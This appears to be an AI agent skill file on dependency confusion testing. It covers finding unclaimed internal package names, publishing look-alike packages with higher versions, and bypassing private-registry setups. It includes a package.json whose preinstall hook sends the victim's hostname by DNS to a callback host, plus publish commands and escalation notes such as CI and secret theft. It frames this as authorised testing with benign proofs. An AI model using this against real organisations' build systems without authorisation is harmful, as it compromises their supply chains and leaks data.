---
name: dependency-confusion
description: "Dependency confusion testing. Use when you can read a target's package manifests (package.json, requirements.txt, pom.xml) and spot internal package names not on public registries."
metadata:
  user-invocable: "true"
---

# Dependency Confusion

## Shortcut
Collect dependency names from leaked/public manifests. For each, check whether the name is unclaimed on the public registry (npm/PyPI/RubyGems/Maven). Claim an unregistered internal name with a higher version and a benign install-time callback — if their build pulls yours, you have RCE in their pipeline.

## Detection
- Diff manifest deps against the public registry: a name returning 404 on npmjs/PyPI but used internally = candidate.
- False positives: scoped packages (`@org/pkg`) tied to a private scope, or names already owned by the target. A callback from the *target's* build infra (not random installers) is the real signal — scope it tightly.

## Payloads
Find candidates:
```bash
confused -l npm package.json
confused -l pip requirements.txt
```
Publish a claiming package with an OOB callback (npm example, `package.json`):
```json
{ "name": "internal-pkg", "version": "99.0.0",
  "scripts": { "preinstall": "nslookup $(hostname).<collab>" } }
```
```bash
npm publish
```
(PyPI: callback in `setup.py`'s install cmd; mark version higher than the internal one.)

## Bypasses
- Private registry configured but with public fallback -> higher public version still wins in some resolvers.
- Scoped names: try registering the scope if the org never claimed it on the public registry.

## Escalation & Impact
- Install-time code exec on build servers/developer machines -> CI compromise, source/secret theft, supply-chain foothold.
- Prove with a DNS/HTTP callback carrying hostname+user only; do not exfiltrate real data or persist.

## Tools
- [confused](https://github.com/visma-prodsec/confused), [DepFuzzer](https://github.com/synacktiv/DepFuzzer), Collaborator/interactsh for the callback.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Dependency%20Confusion
- https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610
